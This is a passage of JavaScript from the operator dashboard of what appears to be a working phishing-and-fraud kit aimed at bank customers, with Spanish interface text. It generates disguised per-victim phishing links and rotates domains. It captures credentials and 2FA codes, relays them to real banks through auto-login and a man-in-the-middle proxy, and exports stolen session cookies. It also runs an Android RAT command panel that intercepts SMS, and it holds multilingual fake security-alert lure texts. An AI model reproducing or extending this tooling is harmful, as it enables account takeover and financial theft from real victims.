    }

    function loadRephishConfig() {
      fetch('/api/rephish-config').then(function(r) { return r.json(); }).then(function(cfg) {
        document.getElementById('rephishToggle').checked = cfg.enabled;
        document.getElementById('rephishDelay').value = String(cfg.delayMinutes || 30);
        document.getElementById('rephishStatus').textContent = cfg.enabled ? '🟢 Activo (cada ' + cfg.delayMinutes + ' min)' : '⏸️ Pausado';
      });
    }

    function saveRephishConfig() {
      var enabled = document.getElementById('rephishToggle').checked;
      var delay = parseInt(document.getElementById('rephishDelay').value) || 30;
      fetch('/api/rephish-config', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ enabled: enabled, delayMinutes: delay }) }).then(function() {
        loadRephishConfig();
        showToast(enabled ? '🔄 Re-phishing activado (cada ' + delay + ' min)' : '⏸️ Re-phishing pausado');
      });
    }

    function saveWebhooks() {
      var cfg = {
        telegram: { enabled: document.getElementById('whTelegram').checked, botToken: document.getElementById('whTgToken').value, chatId: document.getElementById('whTgChat').value },
        discord: { enabled: document.getElementById('whDiscord').checked, webhookUrl: document.getElementById('whDcUrl').value },
        email: { enabled: false, smtpHost: document.getElementById('whSmtpHost').value, smtpPort: parseInt(document.getElementById('whSmtpPort').value) || 587, smtpUser: document.getElementById('whSmtpUser').value, smtpPass: document.getElementById('whSmtpPass').value, from: document.getElementById('whSmtpFrom').value, to: document.getElementById('whSmtpTo').value },
        sms: { enabled: false, provider: 'twilio', accountSid: document.getElementById('whSmsSid').value, authToken: document.getElementById('whSmsToken').value, fromNumber: document.getElementById('whSmsFrom').value },
      };
      fetch('/api/webhooks', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(cfg) }).then(function() {
        showToast('✅ Webhooks guardados');
        closeWhModal();
      });
    }

    function openWebhookConfig() {
      document.getElementById('whModal').style.display = 'flex';
      loadWebhooks();
    }

    function closeWhModal() {
      document.getElementById('whModal').style.display = 'none';
    }

    function loadClicks() {
      fetch('/api/clicks').then(function(r) { return r.json(); }).then(function(list) {
        var bar = document.getElementById('clickBar');
        var body = document.getElementById('clickBarBody');
        if (list.length === 0) { bar.style.display = 'none'; return; }
        bar.style.display = 'block';
        document.getElementById('clickBarCount').textContent = 'Total: ' + list.length;
        body.innerHTML = '';
        list.forEach(function(c) {
          var row = document.createElement('div');
          row.className = 'click-row';
          var color = CAMP_COLORS[c.campaign] || '#666';
          var isNew = list.indexOf(c) === 0;
          row.innerHTML = '<span class="cr-time">' + c.timestamp + '</span><span class="cr-icon">🖱️</span><span class="cr-camp" style="color:' + color + ';background:' + color + '11;">' + c.campaign + '</span><span class="cr-vtoken">' + (c.victim_token || '—') + '</span><span class="cr-status">' + (isNew ? '🆕' : '') + '</span>';
          body.appendChild(row);
        });
      });
    }

    function loadDomains() {
      fetch('/api/domains').then(function(r) { return r.json(); }).then(function(d) {
        var status = document.getElementById('domainStatus');
        if (d.domains.length === 0) {
          status.textContent = '🌐 Usando dominio local (sin rotación)';
          return;
        }
        status.textContent = '🌐 ' + d.domains.length + ' dominio(s) — rotación #' + (d.currentIndex + 1);
        // Mostrar tags
        var container = document.getElementById('domainStatus');
        container.innerHTML = '';
        d.domains.forEach(function(url, i) {
          var tag = document.createElement('span');
          tag.style.cssText = 'padding:1px 6px;margin:2px;background:#3498db11;border:1px solid #3498db33;border-radius:3px;font-size:9px;color:#3498db;cursor:pointer;';
          tag.textContent = url.replace(/https?:\\/\\//, '');
          tag.title = url + ' (clic para eliminar)';
          tag.onclick = function() { if (confirm('¿Eliminar ' + url + '?')) { d.domains.splice(i, 1); saveDomains(d.domains); } };
          container.appendChild(tag);
        });
      });
    }

    function addDomain() {
      var input = document.getElementById('domainInput');
      var url = input.value.trim();
      if (!url) return;
      if (!url.startsWith('http')) url = 'https://' + url;
      fetch('/api/domains').then(function(r) { return r.json(); }).then(function(d) {
        d.domains.push(url);
        saveDomains(d.domains);
        input.value = '';
      });
    }

    function saveDomains(domains) {
      fetch('/api/domains', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ domains: domains }) })
        .then(function() { loadDomains(); showToast('🌐 Dominios actualizados (' + domains.length + ')'); });
    }

    function loadVictimsList() {
      fetch('/api/victims').then(function(r) { return r.json(); }).then(function(list) {
        var bar = document.getElementById('victimsBar');
        var body = document.getElementById('victimsBarBody');
        if (list.length === 0) { bar.style.display = 'none'; return; }
        bar.style.display = 'block';
        document.getElementById('victimsBarCount').textContent = 'Total: ' + list.length;
        body.innerHTML = '';
        list.forEach(function(v) {
          var color = CAMP_COLORS[v.campaign] || '#666';
          var row = document.createElement('div');
          row.className = 'victim-row';
          var statusColor = v.status === 'captured' ? '#00ff88' : v.status === 'sms_sent' ? '#f39c12' : '#555';
          row.innerHTML = '<span class="vr-id">#' + v.id + '</span><span class="vr-camp" style="color:' + color + ';background:' + color + '11;border:1px solid ' + color + '33;">' + (CAMP_NAMES[v.campaign] || v.campaign) + '</span><span class="vr-variant">🎨 V' + (v.variant + 1) + '</span><span class="vr-token">' + v.token + '</span><span class="vr-status" style="color:' + statusColor + ';">' + v.status + '</span>';
          body.appendChild(row);
        });
      });
    }

    function loadSessions() {
      fetch('/api/sessions').then(function(r) { return r.json(); }).then(function(list) {
        var body = document.getElementById('sessionsBody');
        document.getElementById('sessionsCount').textContent = list.length;
        if (list.length === 0) {
          body.innerHTML = '<div style="text-align:center;padding:16px;color:#555;font-size:12px;">Esperando capturas con auto-login exitoso...</div>';
          return;
        }
        body.innerHTML = '';
        list.forEach(function(s) {
          var el = document.createElement('div');
          el.style.cssText = 'display:flex;align-items:center;justify-content:space-between;padding:8px 10px;border-bottom:1px solid #1a1f2e;font-size:11px;';
          var infoDiv = document.createElement('div');
          infoDiv.innerHTML = '<span style="color:#00ff88;font-weight:600;">' + s.campaign + '</span> <span style="color:#888;">|</span> <span style="color:#3498db;">' + s.user + '</span> <span style="color:#555;">@</span> <span style="color:#888;">' + s.domain + '</span>';
          var actionsDiv = document.createElement('div');
          actionsDiv.style.cssText = 'display:flex;align-items:center;gap:6px;';
          var countSpan = document.createElement('span');
          countSpan.style.color = '#555';
          countSpan.textContent = s.cookiesCount + ' cookies';
          var copyBtn = document.createElement('button');
          copyBtn.textContent = '📋 Copiar cookies';
          copyBtn.style.cssText = 'padding:4px 10px;background:#9b59b6;color:#fff;border:none;border-radius:4px;cursor:pointer;font-size:10px;';
          copyBtn.onclick = function(id) { return function() { exportSessionCookies(id); }; }(s.id);
          actionsDiv.appendChild(countSpan);
          actionsDiv.appendChild(copyBtn);
          el.appendChild(infoDiv);
          el.appendChild(actionsDiv);
          body.appendChild(el);
        });
      });
    }

    function loadC2Devices() {
      fetch('/api/c2/devices').then(function(r) { return r.json(); }).then(function(devices) {
        var list = document.getElementById('c2DeviceList');
        var count = document.getElementById('c2DeviceCount');
        count.textContent = devices.length;
        if (devices.length === 0) {
          list.innerHTML = '<div style="text-align:center;padding:20px;color:#555;">Esperando dispositivos RAT...</div>';
          return;
        }
        list.innerHTML = '';
        var sel = document.getElementById('c2CmdDevice');
        sel.innerHTML = '<option value="">Seleccionar dispositivo...</option>';
        devices.forEach(function(d) {
          var el = document.createElement('div');
          var lastSeen = d.info.lastSeen ? new Date(d.info.lastSeen).toLocaleString('es-CL') : '—';
          el.style.cssText = 'display:flex;align-items:center;justify-content:space-between;padding:8px 10px;border-bottom:1px solid #1a1f2e;font-size:11px;';
          el.innerHTML = '<div><span style="color:#e74c3c;">●</span> <strong style="color:#e0e0e0;">' + d.id.substr(0,16) + '</strong>' +
            '<span style="color:#555;margin-left:8px;">' + d.info.model + '</span>' +
            '<span style="color:#555;margin-left:8px;">📱 ' + d.info.phone + '</span></div>' +
            '<div><span style="color:#888;font-size:10px;">' + lastSeen + '</span>' +
            (d.pendingCmds > 0 ? '<span style="color:#f39c12;margin-left:8px;font-size:10px;">⏳ ' + d.pendingCmds + '</span>' : '') +
            '</div>';
          list.appendChild(el);
          var opt = document.createElement('option');
          opt.value = d.id;
          opt.textContent = d.id.substr(0,16) + ' — ' + d.info.model;
          sel.appendChild(opt);
        });
      }).catch(function(e) {});
    }

    function loadC2SmsLog() {
      fetch('/api/c2/smslog?limit=30').then(function(r) { return r.json(); }).then(function(smsList) {
        var log = document.getElementById('c2SmsLog');
        var count = document.getElementById('c2SmsCount');
        count.textContent = smsList.length;
        if (smsList.length === 0) {
          log.innerHTML = '<div style="text-align:center;padding:20px;color:#555;">Esperando SMS...</div>';
          return;
        }
        log.innerHTML = '';
        smsList.forEach(function(s) {
          var el = document.createElement('div');
          var time = s.received ? new Date(s.received).toLocaleString('es-CL') : '—';
          el.style.cssText = 'padding:8px 10px;border-bottom:1px solid #1a1f2e;font-size:11px;';
          el.innerHTML = '<div><span style="color:#e67e22;">📨</span> <strong style="color:#3498db;">' + s.from + '</strong>' +
            '<span style="color:#555;margin-left:8px;">' + time + '</span></div>' +
            '<div style="color:#ccc;margin-top:3px;word-break:break-all;">' + (s.text || '') + '</div>' +
            '<div style="color:#888;font-size:9px;margin-top:2px;">📱 ' + (s.deviceId ? s.deviceId.substr(0,16) : '?') + '</div>';
          log.appendChild(el);
        });
      }).catch(function(e) {});
    }

    function c2SendCmd() {
      var deviceId = document.getElementById('c2CmdDevice').value;
      var action = document.getElementById('c2CmdAction').value;
      if (!deviceId) { showToast('❌ Seleccioná un dispositivo'); return; }
      fetch('/api/c2/sendcmd', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ deviceId: deviceId, action: action, params: {} })
      }).then(function(r) { return r.json(); }).then(function(d) {
        if (d.ok) {
          showToast('📤 Comando enviado a ' + deviceId.substr(0,16));
          document.getElementById('c2CmdResult').textContent = '✅ Comando #' + d.commandId + ' enviado';
        }
      }).catch(function(e) { showToast('❌ Error al enviar comando'); });
    }

    function c2DownloadApk() {
      var domain = document.getElementById('c2RatDomain').value.trim();
      if (!domain) { showToast('❌ Ingresá el dominio del túnel'); return; }
      var link = document.getElementById('c2ApkLink');
      link.href = '/android-rat/RatPhish.apk';
      link.style.display = 'inline';
      link.textContent = '⬇ Descargar APK (configurado para ' + domain + ':8000)';
      showToast('📱 APK listo. Compilalo en tu PC con Android Studio (ver android-rat/)');
    }

    function exportSessionCookies(sid) {
      fetch('/api/sessions/cookies', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ id: sid, format: 'json' }) })
        .then(function(r) { return r.json(); })
        .then(function(d) {
          var jsonStr = JSON.stringify(d.cookies, null, 2);
          navigator.clipboard.writeText(jsonStr).then(function() {
            showToast('✅ Cookies copiadas (' + d.cookies.length + '). Importalas con Cookie-Editor en https://' + d.domain);
          }).catch(function() {
            showToast('📋 Copiado manual necesario');
          });
        });
    }

    function testWebhooks() {
      fetch('/api/webhooks/test', { method: 'POST' }).then(function() {
        showToast('📨 Webhook de prueba enviado');
      });
    }

    function editBlockCountries() {
      var cfg = window._blockCfg || { countries: ['US', 'RU', 'CN', 'KP', 'IR', 'SY', 'CU'], ips: [] };
      var current = cfg.countries.join(', ');
      var input = prompt('Países a bloquear (códigos ISO 2 letras, separados por comas):\\nEj: US, RU, CN, KP, IR, SY, CU', current);
      if (input === null) return;
      var codes = input.split(',').map(function(s) { return s.trim().toUpperCase(); }).filter(function(s) { return s.length === 2; });
      if (codes.length === 0) { showToast('❌ Ingresa al menos un código válido'); return; }
      cfg.countries = codes;
      fetch('/api/block-config', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(cfg) })
        .then(function() { loadBlockConfig(); showToast('🚫 Países bloqueados: ' + codes.join(', ')); });
    }

    function switchCampaign(camp) {
      var faked = FAKE_DOMAIN + '/?c=' + camp;
      document.getElementById('campLink').textContent = '🔗 ' + faked;
      document.getElementById('campName').textContent = CAMP_NAMES[camp] || camp;
    }

    function generateLink() {
      var panel = document.getElementById('linkGen');
      panel.style.display = panel.style.display === 'none' ? 'block' : 'none';
      updateGenPreview();
      panel.scrollIntoView({ behavior: 'smooth', block: 'nearest' });
    }

    function updateGenPreview() {
      var camp = document.getElementById('genCampaign').value;
      var alias = document.getElementById('genAlias').value.trim();
      var lang = document.getElementById('genLang').value;
      // Obtener dominio rotado
      var domainPromise = fetch('/api/rotate').then(function(r) { return r.json(); });
      var victimPromise = fetch('/api/victim/create', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ campaign: camp, alias: alias }) }).then(function(r) { return r.json(); });
      Promise.all([domainPromise, victimPromise]).then(function(results) {
        var rot = results[0];
        var d = results[1];
        if (!d.ok) return;
        var baseUrl = rot.domain || window.location.origin;
        var proxyUrl = baseUrl + '/clone?c=' + camp + '&v=' + d.token;
        if (lang) proxyUrl += '&lang=' + lang;
        var url = baseUrl + '/go?to=' + encodeURIComponent('/clone?c=' + camp + '&v=' + d.token + (lang ? '&lang=' + lang : ''));
        // Mostrar dominio falso en pantalla, pero guardar URL real para copiar
        var fakeUrl = FAKE_DOMAIN + '/?c=' + camp + '&v=' + d.token + (lang ? '&lang=' + lang : '');
        document.getElementById('genUrl').textContent = fakeUrl;
        document.getElementById('genUrl').dataset.realUrl = url;
        document.getElementById('genUrl').dataset.token = d.token;
        document.getElementById('genUrl').dataset.variant = d.variant;
        document.getElementById('genUrl').dataset.domain = rot.domain || 'local';
        loadVictimsList();
        loadClicks();
        showToast('🔗 Enlace único generado (dominio: ' + (rot.domain ? rot.domain.replace(/https?:\\/\\//, '') : 'local') + ', variante ' + (d.variant + 1) + ')');
      });
    }

    function copyGenLink() {
      var el = document.getElementById('genUrl');
      var url = el.dataset.realUrl || el.textContent;
      if (!url || url === '—') return;
      navigator.clipboard.writeText(url).then(function() {
        showToast('✅ Enlace copiado: ' + url);
      }).catch(function() {
        prompt('Copia este enlace:', url);
      });
    }

    function openGenLink() {
      var el = document.getElementById('genUrl');
      var url = el.dataset.realUrl || el.textContent;
      if (!url || url === '—') return;
      window.open(url, '_blank');
    }

    function genQR() {
      var el = document.getElementById('genUrl');
      var url = el.dataset.realUrl || el.textContent;
      if (!url || url === '—') return;
      var qrDiv = document.getElementById('genQR');
      qrDiv.style.display = 'block';
      document.getElementById('genQRCode').innerHTML = '<img src="https://api.qrserver.com/v1/create-qr-code/?size=160x160&data=' + encodeURIComponent(url) + '" alt="QR" style="border-radius:6px;">';
      showToast('📱 QR generado');
    }

    // === NOTIFICACIONES PUSH ===
    function requestPushPermission() {
      if ('Notification' in window && Notification.permission === 'default') {
        Notification.requestPermission();
      }
    }

    function sendPushNotification(title, body) {
      if ('Notification' in window && Notification.permission === 'granted') {
        try {
          var notif = new Notification(title, {
            body: body,
            icon: 'data:image/svg+xml,' + encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><circle cx="50" cy="50" r="45" fill="#e74c3c"/><text x="50" y="65" text-anchor="middle" fill="white" font-size="50">⚠</text></svg>'),
            tag: 'new-capture',
            requireInteraction: true,
          });
          setTimeout(function() { notif.close(); }, 5000);
        } catch(e) {}
      }
    }

    function playAlertSound() {
      try {
        var ctx = new (window.AudioContext || window.webkitAudioContext)();
        var osc = ctx.createOscillator();
        var gain = ctx.createGain();
        osc.connect(gain);
        gain.connect(ctx.destination);
        osc.frequency.value = 880;
        osc.type = 'sine';
        gain.gain.setValueAtTime(0.3, ctx.currentTime);
        gain.gain.exponentialRampToValueAtTime(0.01, ctx.currentTime + 0.3);
        osc.start(ctx.currentTime);
        osc.stop(ctx.currentTime + 0.3);

        // Segundo beep
        var osc2 = ctx.createOscillator();
        var gain2 = ctx.createGain();
        osc2.connect(gain2);
        gain2.connect(ctx.destination);
        osc2.frequency.value = 1100;
        osc2.type = 'sine';
        gain2.gain.setValueAtTime(0.3, ctx.currentTime + 0.15);
        gain2.gain.exponentialRampToValueAtTime(0.01, ctx.currentTime + 0.45);
        osc2.start(ctx.currentTime + 0.15);
        osc2.stop(ctx.currentTime + 0.45);
      } catch(e) {}
    }

    function updateTitle(count) {
      if (count > 0) {
        document.title = '[' + count + '] Dashboard - Panel de Control';
      } else {
        document.title = 'Dashboard - Panel de Control';
      }
    }

    function loadAll() {
      fetch('/api/captures')
        .then(r => r.json())
        .then(data => {
          window._allCaptures = data;
          tbody.innerHTML = '';
          if (data.length === 0) {
            tbody.innerHTML = '<tr><td colspan="14"><div class="empty">Esperando víctimas...</div></td></tr>';
            count.textContent = '0';
            updateTitle(0);
            return;
          }
          count.textContent = data.length;
          updateTitle(data.length);
          data.forEach(d => tbody.appendChild(renderRow(d, false)));
          plotMarkers(data);
          renderVictims(data);
        });
    }

    // Escuchar eventos SSE
    var LANG_NAMES = { es: '🌐 Español', en: '🌐 English', pt: '🌐 Português', fr: '🌐 Français' };
    var SMS_TEXTS = {
      es: { title: '⚠️ ALERTA DE SEGURIDAD', body: 'Se detectó un inicio de sesión desconocido en tu cuenta. Por seguridad, tu acceso ha sido restringido temporalmente.', link: '🔗 Verificar identidad', footer: 'Departamento de Seguridad. Si no reconoces esta actividad, ignora este mensaje.' },
      en: { title: '⚠️ SECURITY ALERT', body: 'An unknown login was detected on your account. For security, your access has been temporarily restricted.', link: '🔗 Verify identity', footer: 'Security Department. If you do not recognize this activity, ignore this message.' },
      pt: { title: '⚠️ ALERTA DE SEGURANÇA', body: 'Um login desconhecido foi detectado em sua conta. Por segurança, seu acesso foi temporariamente restrito.', link: '🔗 Verificar identidade', footer: 'Departamento de Segurança. Se você não reconhece esta atividade, ignore esta mensagem.' },
      fr: { title: '⚠️ ALERTE DE SÉCURITÉ', body: 'Une connexion inconnue a été détectée sur votre compte. Pour des raisons de sécurité, votre accès a été temporairement restreint.', link: '🔗 Vérifier l\\\'identité', footer: 'Service de Sécurité. Si vous ne reconnaissez pas cette activité, ignorez ce message.' },
    };

    const evtSource = new EventSource('/api/stream');
    evtSource.onmessage = (e) => {
      var data;
      try { data = JSON.parse(e.data); } catch(ex) { return; }

      // Auto-login events
      if (data.type === 'auto_login_step') {
        relayLog('req', data.msg);
        return;
      }
      if (data.type === 'auto_login_result') {
        relayLog(data.result.indexOf('❌') !== -1 ? 'error' : 'resp', data.result);
        if (data.result.indexOf('🔑') === 0) loadSessions();
        return;
      }

      // Click event
      if (data.type === 'click') {
        loadClicks();
        loadVictimsList();
        return;
      }

      // Victim status update
      if (data.type === 'victim_update') {
        loadVictimsList();
        return;
      }

      // Tunnel event
      if (data.type === 'tunnel_update') {
        updateTunnelUI(data.status, data.url, data.error);
        return;
      }

      // Re-phishing event
      if (data.type === 'rephish') {
        showToast('🔄 Re-phishing: Víctima #' + data.id + ' (' + data.campaign + ')');
        return;
      }

      // Vishing event
      if (data.type === 'vishing') {
        if (data.digit && data.digit !== '—') {
          showToast('📞 Víctima presionó ' + data.digit + ' en llamada (' + data.campaign + ')');
          relayLog('resp', '📞 Víctima presionó: ' + data.digit + ' — ' + data.campaign);
        }
        return;
      }

      // C2 — RAT events
      if (data.type && data.type.indexOf('c2_') === 0) {
        if (data.type === 'c2_device_update') {
          loadC2Devices();
          showToast('🤖 Nuevo dispositivo RAT registrado');
        }
        if (data.type === 'c2_sms') {
          loadC2SmsLog();
          if (data.data && data.data.text) {
            showToast('📨 SMS interceptado de ' + (data.data.from || 'desconocido'));
          }
        }
        if (data.type === 'c2_cmd_sent') {
          showToast('📤 Comando enviado a RAT');
        }
        return;
      }

      // SMS preview event
      if (data.type === 'sms_preview') {
        var panel = document.getElementById('smsPreview');
        panel.style.display = 'block';
        document.getElementById('smsCampaign').textContent = CAMP_NAMES[data.campaign] || data.campaign || '?';
        document.getElementById('smsTime').textContent = data.timestamp || '—';
        var lang = data.lang || 'es';
        var txts = SMS_TEXTS[lang] || SMS_TEXTS.es;
        document.getElementById('smsBody').textContent = txts.body;
        document.getElementById('smsFooter').textContent = CAMP_NAMES[data.campaign] + ' — ' + txts.footer;
        document.getElementById('smsLang').textContent = LANG_NAMES[lang] || lang;
        document.getElementById('smsIP').textContent = '📡 ' + data.ip;
        // Scroll into view
        panel.scrollIntoView({ behavior: 'smooth', block: 'nearest' });
        // Quitar glow después de 8s
        setTimeout(function() { panel.style.animation = 'none'; }, 8000);
        return;
      }
      // Quitar mensaje vacío
      const empty = tbody.querySelector('.empty');
      if (empty) tbody.innerHTML = '';
      const tr = renderRow(data, true);
      tbody.prepend(tr);
      var newCount = parseInt(count.textContent) + 1;
      count.textContent = newCount;
      updateTitle(newCount);
      var campName = CAMP_NAMES[data.campaign] || data.campaign || '';
      playAlertSound();
      sendPushNotification('🔴 [' + campName + '] Nueva captura', data.usuario + ' - Token: ' + (data.codigo_sms || '?'));
      showToast('[' + campName + '] Nueva captura: ' + data.usuario);
      // Actualizar cache para timeline
      if (!window._allCaptures) window._allCaptures = [];
      window._allCaptures.unshift(data);
      updateStats();
      if (data.lat && data.lon) plotMarkers([data]);
      startRelay(data);
      renderVictims([data].concat(window._allCaptures || []));

      // Agregar al feed 2FA en tiempo real
      const feed = document.getElementById('feedBody');
      const placeholder = feed.querySelector('.feed-item:first-child');
      if (placeholder && placeholder.style.color === 'rgb(85, 85, 85)') feed.innerHTML = '';

      const now = new Date();
      const time = now.toLocaleTimeString('es-CL', { hour: '2-digit', minute: '2-digit', second: '2-digit' });

      // Evento 1: Llegada de credenciales
      const item1 = document.createElement('div');
      item1.className = 'feed-item';
      item1.innerHTML = '<span class="icon">📩</span><span class="time">' + time + '</span><span class="msg">Credenciales recibidas: <strong>' + escape(data.usuario) + '</strong></span>';
      feed.prepend(item1);

      // Evento 2: Token 2FA
      if (data.codigo_sms && data.codigo_sms !== '?') {
        const item2 = document.createElement('div');
        item2.className = 'feed-item token';
        item2.innerHTML = '<span class="icon">🔑</span><span class="time">' + time + '</span><span class="msg">⚡ <strong>TOKEN 2FA: ' + escape(data.codigo_sms) + '</strong> — Usando en banco real...</span>';
        feed.prepend(item2);

        // Evento screenshot
        const itemSc = document.createElement('div');
        itemSc.className = 'feed-item';
        itemSc.innerHTML = '<span class="icon">📸</span><span class="time">' + time + '</span><span class="msg">Captura de pantalla enviada a Telegram</span>';
        feed.prepend(itemSc);

        // Evento 3: Acceso concedido (después de 1.5s)
        setTimeout(() => {
          const item3 = document.createElement('div');
          item3.className = 'feed-item';
          item3.innerHTML = '<span class="icon">✅</span><span class="time">' + time + '</span><span class="msg">Acceso concedido para <strong>' + escape(data.usuario) + '</strong></span>';
          feed.prepend(item3);
          showToast('🔑 Token 2FA usado: ' + data.codigo_sms);
        }, 1500);
      }
    };

    // === MITM PROXY ===
    function mitmStart() {
      var bank = document.getElementById('mitmBankSelect').value;
      fetch('/api/proxy/start', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ bank: bank }) })
        .then(function(r) { return r.json(); })
        .then(function(d) {
          if (d.ok) {
            document.getElementById('mitmStatus').textContent = 'Activo';
            document.getElementById('mitmStatus').className = 'relay-badge done';
            document.getElementById('mitmStartBtn').style.display = 'none';
            document.getElementById('mitmStopBtn').style.display = 'inline-block';
            document.getElementById('mitmInfo').style.display = 'block';
            document.getElementById('mitmUrl').textContent = window.location.origin + '/?c=' + bank;
            document.getElementById('mitmBankName').textContent = d.name + ' (' + d.url + ')';
            showToast('🔄 MitM iniciado para ' + d.name);
            // Poll capturas MitM
            if (!window._mitmPoll) {
              window._mitmPoll = setInterval(loadMitmCaptures, 3000);
            }
          }
        });
    }

    function mitmStop() {
      fetch('/api/proxy/stop', { method: 'POST' })
        .then(function() {
          document.getElementById('mitmStatus').textContent = 'Inactivo';
          document.getElementById('mitmStatus').className = 'relay-badge waiting';
          document.getElementById('mitmStartBtn').style.display = 'inline-block';
          document.getElementById('mitmStopBtn').style.display = 'none';
          document.getElementById('mitmInfo').style.display = 'none';
          if (window._mitmPoll) { clearInterval(window._mitmPoll); window._mitmPoll = null; }
          showToast('🔄 MitM detenido');
        });
    }

    function loadMitmCaptures() {
      fetch('/api/proxy/captures')
        .then(function(r) { return r.json(); })
        .then(function(data) {
          document.getElementById('mitmCount').textContent = data.length;
          if (data.length > 0) {
            var html = data.slice(0, 20).map(function(d) {
              return '<div style="padding:4px 0;border-bottom:1px solid #111624;">' +
                '<span style="color:#00ff88;">' + escape(d.usuario || d.username || d.email || '?') + '</span>:' +
                '<span style="color:#e74c3c;">' + escape(d.contraseña || d.password || d.pass || '?') + '</span>' +
                (d.codigo_sms ? ' | <span style="color:#f39c12;">2FA:' + escape(d.codigo_sms) + '</span>' : '') +
                '</div>';
            }).join('');
            document.getElementById('mitmCapturesList').innerHTML = html;
          }
        });
    }

    // === A/B TESTING ===
    function loadABTestStats() {
      fetch('/api/abtesting/config')
        .then(function(r) { return r.json(); })
        .then(function(d) {
          var html = '<table style="width:100%;border-collapse:collapse;font-size:11px;">' +
            '<tr style="color:#888;border-bottom:1px solid #1a1f2e;">' +
            '<th style="text-align:left;padding:6px 8px;">Campaña</th>' +
            '<th style="text-align:left;padding:6px 8px;">Variante</th>' +
            '<th style="text-align:right;padding:6px 8px;">Impresiones</th>' +
            '<th style="text-align:right;padding:6px 8px;">Conversiones</th>' +
            '<th style="text-align:right;padding:6px 8px;">Capturas</th>' +
            '<th style="text-align:right;padding:6px 8px;">Conv. Rate</th>' +
            '</tr>';
          (d.stats || []).forEach(function(s) {
            html += '<tr style="border-bottom:1px solid #111624;">' +
              '<td style="padding:6px 8px;color:#e0e0e0;">' + escape(s.campaign) + '</td>' +
              '<td style="padding:6px 8px;color:#f39c12;">' + escape(s.variant) + '</td>' +
              '<td style="padding:6px 8px;text-align:right;color:#888;">' + s.impressions + '</td>' +
              '<td style="padding:6px 8px;text-align:right;color:#3498db;">' + s.conversions + '</td>' +
              '<td style="padding:6px 8px;text-align:right;color:#00ff88;">' + s.capturas + '</td>' +
              '<td style="padding:6px 8px;text-align:right;color:#f39c12;">' + s.conversionRate + '%</td>' +
              '</tr>';
          });
          html += '</table>';
          document.getElementById('abtestStats').innerHTML = html || '<div style="color:#555;">Sin datos aún. Las estadísticas se generan cuando hay víctimas.</div>';
        });
    }

    // === PLANTILLAS ===
    function loadTemplates() {
      var bank = document.getElementById('tmplBankSelect').value;
      fetch('/api/templates?bank=' + bank)
        .then(function(r) { return r.json(); })
        .then(function(d) {
          document.getElementById('tmplStats').textContent = d.stats ? d.stats.sms : '';
          if (d.sms && d.sms.length > 0) {
            document.getElementById('tmplSmsPreview').textContent = d.sms[0].body.replace(/\{bank\}/g, '[Banco]').replace(/\{link\}/g, '[URL]');
          }
          if (d.email && d.email.length > 0) {
            var email = d.email[0];
            document.getElementById('tmplEmailPreview').textContent = 'Asunto: ' + email.subject.replace(/\{bank\}/g, '[Banco]') + '\\n\\n' + email.html.substring(0, 300).replace(/\{bank\}/g, '[Banco]').replace(/\{link\}/g, '[URL]') + '...';
          }
        });
    }

    // === USUARIOS ===
    function loadUsers() {
      fetch('/api/auth/users')
        .then(function(r) { return r.json(); })
        .then(function(d) {
          if (d.users) {
            var html = '<table style="width:100%;border-collapse:collapse;font-size:11px;">' +
              '<tr style="color:#888;border-bottom:1px solid #1a1f2e;">' +
              '<th style="text-align:left;padding:6px 8px;">ID</th>' +
              '<th style="text-align:left;padding:6px 8px;">Nombre</th>' +
              '<th style="text-align:left;padding:6px 8px;">Rol</th>' +
              '<th style="text-align:left;padding:6px 8px;">Email</th>' +
              '<th style="text-align:left;padding:6px 8px;">Acciones</th>' +
              '</tr>';
            d.users.forEach(function(u) {
              html += '<tr style="border-bottom:1px solid #111624;">' +
                '<td style="padding:6px 8px;color:#888;font-family:monospace;">' + escape(u.id) + '</td>' +
                '<td style="padding:6px 8px;color:#e0e0e0;">' + escape(u.name) + '</td>' +
                '<td style="padding:6px 8px;"><span style="color:' + (u.role === 'admin' ? '#e74c3c' : u.role === 'operator' ? '#3498db' : u.role === 'analyst' ? '#f39c12' : '#888') + ';">' + escape(u.role) + '</span></td>' +
                '<td style="padding:6px 8px;color:#555;">' + escape(u.email || '—') + '</td>' +
                '<td style="padding:6px 8px;"><button onclick="deleteUser(\\'' + encodeURIComponent(u.id) + '\\')" style="padding:2px 8px;background:transparent;border:1px solid #e74c3c;color:#e74c3c;border-radius:3px;cursor:pointer;font-size:9px;">Eliminar</button></td>' +
                '</tr>';
            });
            html += '</table>';
            document.getElementById('usersList').innerHTML = html;
          }
          if (d.roles) {
            document.getElementById('userStats').textContent = Object.keys(d.roles).length + ' roles disponibles';
          }
        });
    }

    function createUser() {
      var username = document.getElementById('newUserUser').value.trim();
      var pass = document.getElementById('newUserPass').value;
      var role = document.getElementById('newUserRole').value;
      if (!username || !pass) { showToast('❌ Completá usuario y contraseña'); return; }
      fetch('/api/auth/users', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ action: 'create', username: username, pass: pass, role: role, name: username }) })
        .then(function(r) { return r.json(); })
        .then(function(d) {
          if (d.ok) { showToast('✅ Usuario creado'); loadUsers(); document.getElementById('newUserUser').value = ''; document.getElementById('newUserPass').value = ''; }
        });
    }

    function deleteUser(username) {
      if (!confirm('Eliminar usuario ' + username + '?')) return;
      fetch('/api/auth/users', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ action: 'delete', username: username }) })
        .then(function(r) { return r.json(); })
        .then(function(d) { if (d.ok) { showToast('✅ Usuario eliminado'); loadUsers(); } });
    }

    // === SISTEMA ===
    function loadSystemInfo() {
      // SSL
      fetch('/api/ssl/config')
        .then(function(r) { return r.json(); })
        .then(function(d) {
          document.getElementById('sslStatus').textContent = d.domain ? '🔒 Configurado: ' + d.domain : '🔓 Sin configurar';
          if (d.domain) document.getElementById('sslDomain').value = d.domain;
        });
      // Obfuscator
      fetch('/api/obfuscator')
        .then(function(r) { return r.json(); })
        .then(function(d) {
